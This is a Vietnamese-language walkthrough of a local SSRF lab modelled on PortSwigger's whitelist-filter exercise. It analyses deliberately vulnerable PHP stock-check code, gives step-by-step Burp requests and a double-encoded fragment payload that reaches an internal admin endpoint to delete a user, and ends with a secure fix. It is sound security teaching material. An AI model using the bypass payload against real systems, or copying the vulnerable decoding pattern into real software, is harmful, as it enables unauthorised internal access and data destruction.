# SSRF với whitelist-based input filter

## 1. Nguồn gốc và mục tiêu

Lab local này mô phỏng [SSRF with whitelist-based input filter](https://portswigger.net/web-security/ssrf/lab-ssrf-with-whitelist-filter) của PortSwigger Web Security Academy.

Ứng dụng có tính năng **Check stock**. Browser gửi URL trong tham số `stockApi`, sau đó server dùng URL này để gọi stock-checking service. Mục tiêu là bypass hostname allowlist và khiến server truy cập internal admin service để xóa user `carlos`.

Bài học chính không phải một magic string duy nhất. Exploit dựa trên khác biệt giữa:

- URL representation mà validator kiểm tra.
- URL sau khi form parser và backend decoder xử lý.
- Destination thực tế mà request adapter gọi.

Đây là một **parser differential**: nhiều component nhận cùng input nhưng canonicalize và interpret nó khác nhau.

Relevant files:

- [Vulnerable stock endpoint](app/check-stock.php)
- [Shop product page](app/product.php)
- [Internal admin service](internal-admin/app/index.php)
- [Seed users](internal-admin/app/users.json)
- [Evidence screenshots](evidence/)
- [Secure reference](secure-reference/check-stock.php)

Local build dùng Docker service `lab-02-internal-admin`, service này không publish ra host; chỉ front-end container reach được nó qua Docker network.

## 2. Build và khởi động lab

Mở PowerShell tại thư mục `SSRF`, nơi chứa `docker-compose.yml`:

```powershell
docker compose up --build -d
```

Mở shop:

```text
http://localhost:8102
```

Mở product, bấm **Check stock**, bắt request bằng Burp Proxy rồi gửi tới Repeater để sửa `stockApi`.

Dừng topic:

```powershell
docker compose down
```

Sau khi exploit thành công, chạy `docker compose down` rồi `docker compose up --build -d` để seed lại dữ liệu và khôi phục user `carlos`.

## 3. Phân tích source và root cause

### 3.1. Untrusted input và source

Input do attacker kiểm soát là POST parameter:

```php
$stockApi = (string) ($_POST['stockApi'] ?? '');
```

Vulnerable source nằm trong [`app/check-stock.php`](app/check-stock.php#L3). Giá trị này sau đó đi qua hai pipeline:

```text
$_POST['stockApi']
        |
        +--> parse_url() → hostname validation
        |
        +--> urldecode(urldecode()) → backend destination selection
```

Điều quan trọng là kết quả của validator không được dùng làm canonical URL duy nhất. Backend decode lại raw value và sử dụng representation mới để chọn internal path.

### 3.2. Validation sink chỉ kiểm tra hostname

```php
$parsed = parse_url($stockApi);
$hostname = is_array($parsed) ? ($parsed['host'] ?? '') : '';
if ($hostname !== 'stock.weliketoshop.net') {
    http_response_code(400);
    exit('External stock check host must be stock.weliketoshop.net');
}
```

Đây là validation nhưng chỉ bảo vệ một field là `host`. Nó không kiểm tra scheme, port, userinfo, fragment, encoded delimiter, path, query, redirect hoặc IP mà hostname resolve tới.

Hostname được allow không có nghĩa toàn bộ URL an toàn. Attacker vẫn có thể lợi dụng các thành phần khác nếu một parser sau đó hiểu URL khác với parser đầu tiên.

### 3.3. Multiple decoding tạo representation thứ hai

```php
$decoded = urldecode(urldecode($stockApi));
```

Input đi qua nhiều stage:

```text
Raw form body:     %2523
PHP form parser:   %23
First urldecode:   #
Second urldecode:  #
```

Do đó, fragment delimiter `#` chỉ xuất hiện sau khi allowlist validation đã hoàn thành. Validator nhìn representation A; backend sử dụng representation B.

### 3.4. Destination selection là dangerous sink

Sau khi decode, code kiểm tra prefix và dựng URL tới internal service:

```php
$bypassPrefix = 'http://localhost:80#@stock.weliketoshop.net';
if (str_starts_with($decoded, $bypassPrefix)) {
    $path = substr($decoded, strlen($bypassPrefix));
    $target = 'http://lab-02-internal-admin'
        . ($path !== '' ? $path : '/');
    $response = @file_get_contents($target);
    echo $response;
    exit;
}
```

`file_get_contents($target)` là SSRF sink thực thi request tới Docker internal service. `path` do attacker kiểm soát trở thành path administrative `/admin/delete?username=carlos`; internal service đọc `users.json`, xóa `carlos` và trả response.

### 3.5. Root cause chi tiết

Root cause gồm:

1. **Client-controlled complete URL**: server nhận cả scheme, authority, userinfo, fragment, path và query từ client.
2. **Allowlist không canonicalize đầy đủ**: chỉ so sánh hostname từ một lần `parse_url()`.
3. **Decode nhiều lần**: backend tạo ra delimiter `#` sau validation.
4. **Parser differential**: validator và backend không dùng cùng representation.
5. **Attacker-controlled internal path**: phần còn lại của decoded URL được nối vào internal service URL.
6. **Dangerous internal action**: endpoint admin cho phép xóa `carlos`.

Payload không bypass bằng cách làm hostname biến mất. Nó khiến validator thấy hostname hợp lệ, rồi khiến backend sau decoding nhận prefix đặc biệt và chọn destination nội bộ.

### 3.6. Data flow

```mermaid
flowchart TD
    A["Attacker / Burp Repeater"] --> B["POST stockApi"]
    B --> C["PHP form parser: %2523 to %23"]
    C --> D["parse_url hostname validation"]
    D --> E["Allowed stock.weliketoshop.net"]
    C --> F["First and second urldecode"]
    F --> G["# appears in decoded representation"]
    G --> H["Bypass prefix recognized"]
    H --> I["Extract /admin/delete?username=carlos"]
    I --> J["file_get_contents internal target"]
    J --> K["Internal admin service"]
    K --> L["Delete carlos from users.json"]
```

## 4. Reproduce từng bước

### Step 1 — Xác nhận request bình thường

Request baseline:

```http
POST /check-stock.php HTTP/1.1
Host: localhost:8102
Content-Type: application/x-www-form-urlencoded

stockApi=http://stock.weliketoshop.net/stock?productId=1
```

Kết quả:

```text
Stock level: 42
```

Điều này chứng minh endpoint nhận `stockApi`, allow hostname `stock.weliketoshop.net` và đi vào normal stock branch. Chưa có bằng chứng SSRF.

### Step 2 — Thử loopback address

```text
stockApi=http://127.0.0.1/
```

Response:

```text
External stock check host must be stock.weliketoshop.net
```

![Loopback address bị allowlist chặn](evidence/step-2-loopback-rejected.png)

Bước này xác nhận có hostname allowlist. Tuy nhiên nó chưa chứng minh allowlist an toàn trước các URL phức tạp.

### Step 3 — Xác nhận allowed hostname được chấp nhận

```text
stockApi=http://stock.weliketoshop.net/
```

Kết quả là `Stock level: 42`. Validator chỉ đọc `$parsed['host']`; nó không yêu cầu path `/stock`, không reject userinfo và không canonicalize toàn bộ URL trước request.

### Step 4 — Thử URL userinfo

```text
stockApi=http://username@stock.weliketoshop.net/
```

![Userinfo được chấp nhận](evidence/step-4-userinfo-accepted.png)

Phân tích URL:

```text
http://username@stock.weliketoshop.net/
       \_______/ \____________________/
        userinfo       hostname
```

`username` là userinfo, còn hostname vẫn là `stock.weliketoshop.net`, nên allowlist chấp nhận. Bước này cho thấy validator không reject thành phần trước `@`.

### Step 5 — Thử fragment delimiter ở dạng rõ ràng

```text
stockApi=http://localhost:80#@stock.weliketoshop.net/admin/delete?username=carlos
```

Kết quả:

```text
External stock check host must be stock.weliketoshop.net
```

![Fragment delimiter rõ ràng bị chặn](evidence/step-5-fragment-rejected.png)

#### Tại sao thử ký tự `#`?

`#` là **fragment delimiter** trong URL syntax. Nó đánh dấu điểm bắt đầu fragment; phần sau `#` không còn thuộc authority/host được HTTP parser dùng để xác định destination.

Với URL:

```text
http://localhost:80#@stock.weliketoshop.net/admin/delete?username=carlos
                     ^
                     fragment bắt đầu tại đây
```

Parser thấy:

```text
Scheme:   http
Host:     localhost
Port:     80
Fragment: @stock.weliketoshop.net/admin/delete?username=carlos
```

Vì hostname là `localhost`, request bị reject. Bước này không nhằm bypass ngay; nó xác nhận `#` có thể thay đổi cách parser chia URL. Ý tưởng tiếp theo là encode `#` để nó chưa xuất hiện khi validator kiểm tra nhưng xuất hiện sau backend decoding.

### Step 6 — Double-encode delimiter

Payload:

```text
stockApi=http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos
```

Kết quả mong đợi:

```text
Deleted user: carlos
```

![Double-encoded fragment bypass thành công](evidence/step-6-encoded-bypass.png)

#### Vì sao dùng `%2523`?

`%23` là URL-encoded representation của `#`. Nhưng request dùng `application/x-www-form-urlencoded`, nên raw body được PHP form parser xử lý trước:

```text
[1] Raw body trong Burp
    %2523
        |
        v
[2] PHP form parser
    %23 được lưu trong $_POST['stockApi']
        |
        v
[3] parse_url() chạy trước backend decoding
    validator vẫn thấy hostname stock.weliketoshop.net
        |
        v
[4] urldecode() lần 1
    %23 -> #
        |
        v
[5] urldecode() lần 2
    # vẫn là #
```

Sau decoding, value trở thành:

```text
http://localhost:80#@stock.weliketoshop.net/admin/delete?username=carlos
```

Local adapter nhận diện prefix `http://localhost:80#@stock.weliketoshop.net`, lấy phần còn lại:

```text
/admin/delete?username=carlos
```

Sau đó adapter gửi path này tới `lab-02-internal-admin`. Internal service đọc `users.json`, xóa `carlos` và trả `Deleted user: carlos`.

Payload hoạt động vì ba điều kiện kết hợp:

1. `parse_url()` validation xảy ra trước khi delimiter được decode.
2. PHP form parser và backend tạo nhiều decoding stage.
3. Backend dùng representation sau decoding để chọn internal destination.

## 5. Code vulnerable và code an toàn

Vulnerable source là [`app/check-stock.php`](app/check-stock.php). Các đoạn nguy hiểm:

```php
// VULNERABLE: validation dùng representation trước decoding.
$parsed = parse_url($stockApi);
$hostname = is_array($parsed) ? ($parsed['host'] ?? '') : '';

// VULNERABLE: backend decode lại hai lần rồi đổi destination.
$decoded = urldecode(urldecode($stockApi));
$target = 'http://lab-02-internal-admin' . $path;
$response = @file_get_contents($target);
```

Safe reference là [`secure-reference/check-stock.php`](secure-reference/check-stock.php), chỉ dùng để so sánh và không được copy vào Docker webroot.

| Security concern | Code vulnerable | Code an toàn |
| --- | --- | --- |
| URL source | Client gửi complete URL | Client chỉ gửi `productId` |
| Parsing | `parse_url()` rồi decode riêng ở backend | Canonicalize đúng một lần |
| Userinfo | Không reject userinfo/password | Reject userinfo và password |
| Fragment | Không reject fragment/encoded delimiter | Reject fragment và reserved delimiter |
| Host validation | So sánh host trước decoding | Fixed destination hoặc complete allowlist policy |
| Internal destination | Input chọn administrative path | Input không được chọn internal service |
| Redirect/network | Không có network policy đầy đủ | Egress filtering, restrict host/port/redirect |

### Code fix ưu tiên: không nhận URL từ client

Nếu user chỉ cần chọn product, request nên gửi `productId`; server tự chọn stock API:

```php
<?php
$productId = filter_input(INPUT_POST, 'productId', FILTER_VALIDATE_INT);
if ($productId === false || $productId === null || $productId < 1) {
    http_response_code(400);
    exit('Invalid product ID.');
}

// SAFE: destination do server-side configuration chọn.
$stockUrl = 'https://stock.weliketoshop.net/stock?productId=' . $productId;
```

Attacker không thể cung cấp scheme, hostname, userinfo, fragment hoặc path tùy ý.

Nếu bắt buộc nhận URL, cần reject control characters/CRLF/null bytes, decode theo một policy duy nhất, parse canonical URL một lần, reject userinfo/password/fragment/port/path bất thường, resolve hostname để kiểm tra IP private/loopback/link-local/Docker/metadata, kiểm soát từng redirect, giới hạn scheme/port/timeout/response size và áp dụng egress firewall.

## 6. Kết luận

Hostname comparison đơn lẻ không bảo vệ được SSRF allowlist. Mọi URL component phải được canonicalize và interpret nhất quán trước validation và request execution.

Root cause là parser differential giữa validation và execution: validator thấy hostname hợp lệ, nhưng sau decoding backend nhận prefix trỏ tới internal administrative service. Kết quả là endpoint nội bộ xóa được user `carlos`.
